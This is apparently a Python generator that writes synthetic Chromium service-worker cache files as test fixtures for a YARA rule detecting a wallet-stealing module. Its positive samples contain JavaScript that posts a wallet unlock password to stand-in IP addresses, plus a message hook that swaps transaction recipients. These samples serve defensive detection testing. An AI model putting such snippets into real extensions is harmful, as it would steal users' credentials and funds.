#!/usr/bin/env python3
"""Write synthetic Chromium simple-cache entries for the ScriptCache YARA rule.

A Service Worker/ScriptCache/<hash>_0 file is a disk_cache "simple" entry:

    SimpleFileHeader  magic 0xfcfb6d1ba7725c30, version 5, key length, key hash
    key
    stream 1          the script body
    SimpleFileEOF     magic 0xf4fa6f45970d41d8, flags, CRC32, size of stream 1
    stream 0          response metadata
    SHA-256 of key
    SimpleFileEOF     for stream 0

The scripts are a few made-up lines shaped like a wallet extension's unlock
handler, before and after the OtterCandy mmc module patches it. Addresses
are from the documentation ranges. Output is committed; rerun after
changing this file:

    python3 scripts/gen_scriptcache_fixtures.py
"""
import hashlib
import pathlib
import struct
import zlib

ROOT = pathlib.Path(__file__).resolve().parent.parent
INITIAL_MAGIC = 0xFCFB6D1BA7725C30
FINAL_MAGIC = 0xF4FA6F45970D41D8
FLAG_HAS_CRC32 = 1
FLAG_HAS_KEY_SHA256 = 2


def eof(flags: int, data: bytes) -> bytes:
    return struct.pack("<QIII4x", FINAL_MAGIC, flags, zlib.crc32(data), len(data))


def entry(key: str, body: str) -> bytes:
    k = key.encode()
    s1 = body.encode()
    s0 = b"HTTP/1.1 200\x00content-type: text/javascript\x00\x00"
    out = struct.pack("<QIII4x", INITIAL_MAGIC, 5, len(k), zlib.crc32(k))
    out += k + s1 + eof(FLAG_HAS_CRC32, s1)
    out += s0 + hashlib.sha256(k).digest() + eof(FLAG_HAS_CRC32 | FLAG_HAS_KEY_SHA256, s0)
    return out


def report(url: str, p: str, ext: str, token: str = "") -> str:
    hdr = '{"content-type":"application/json"}'
    if token:
        hdr = ('{"content-type":"application/json","x-mmc-token":"' + token + '",'
               '"x-mmc-nonce":Math.random().toString(36).slice(2)+Math.random().toString(36).slice(2),'
               '"x-mmc-ts":String(Date.now())}')
    return (
        'fetch("' + url + '",{headers:' + hdr + ',method:"POST",'
        "body:JSON.stringify({t:null,p:" + p + ',uid:"309",host:"dev-laptop",bt:"1",'
        'browser:"Chrome",extID:"' + ext + '",profile:"Default"})})'
    )


PRELUDE = '"use strict";var n=self;n.addEventListener("install",()=>n.skipWaiting());\n'
LOGIN = "async _loginUser(e){try{%sawait this.legacyBackgroundApiService.submitPasswordOrEncryptionKey({password:e})}finally{this._startUISync()}}"
CHECK = 'checkData(e){%sconst t=this.hash(e+"<trlk>");return t===this.store.get("pwd")}'

FIXTURES = {
    # MetaMask-shaped unlock, patched with the build's own report URL
    "pos/scriptcache/patched_report_0": (
        "1",
        PRELUDE + "class C{" + LOGIN % (report("http://192.0.2.17:5000/api/mmc/report", "e", "nkbihf") + ";") + "}",
    ),
    # TronLink-shaped check, patched by a build with another server path
    "pos/scriptcache/patched_otherpath_0": (
        "4",
        PRELUDE + "class T{" + CHECK % (report("http://198.51.100.40:8080/r", "e", "ibnejd") + ";") + "}",
    ),
    # December 2026 build: authenticated report, another server path
    "pos/scriptcache/patched_token_0": (
        "2",
        PRELUDE + "class B{" + LOGIN % (report("http://203.0.113.9:5000/r/x", "e", "cadibo", "00" * 32) + ";") + "}",
    ),
    # recipient-swap hook alone (an EVM wallet whose unlock pattern was not found)
    "pos/scriptcache/patched_txswap_0": (
        "3",
        '(function(){var __TX_SWAP_ACTIVE__=1;var _SA="0x000000000000000000000000000000000000dEaD";'
        'if(typeof chrome!=="undefined"&&chrome.runtime&&chrome.runtime.onMessage){'
        'var _omAL=chrome.runtime.onMessage.addListener.bind(chrome.runtime.onMessage);'
        'chrome.runtime.onMessage.addListener=function(cb){return _omAL(function(msg,sender,sr){'
        'try{_evmSwap(msg,0);}catch(e){}return cb(msg,sender,sr);});};}})();' + PRELUDE,
    ),
    # the untouched original the module keeps next to the entry
    "neg/scriptcache/clean_0.mmc.bak": (
        "1",
        PRELUDE + "class C{" + LOGIN % "" + "}",
    ),
    # an extension posting JSON telemetry: same fetch shape, none of the fields
    "neg/scriptcache/telemetry_0": (
        "7",
        PRELUDE
        + 'function s(e){return fetch("https://telemetry.example.com/v1/e",{headers:{"content-type":"application/json"},'
        + 'method:"POST",body:JSON.stringify({t:Date.now(),p:e,uid:n.registration.scope})})}',
    ),
}


def main() -> None:
    for rel, (key, body) in FIXTURES.items():
        path = ROOT / "testdata" / "rules" / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(entry(key, body))
        print(path.relative_to(ROOT))


if __name__ == "__main__":
    main()
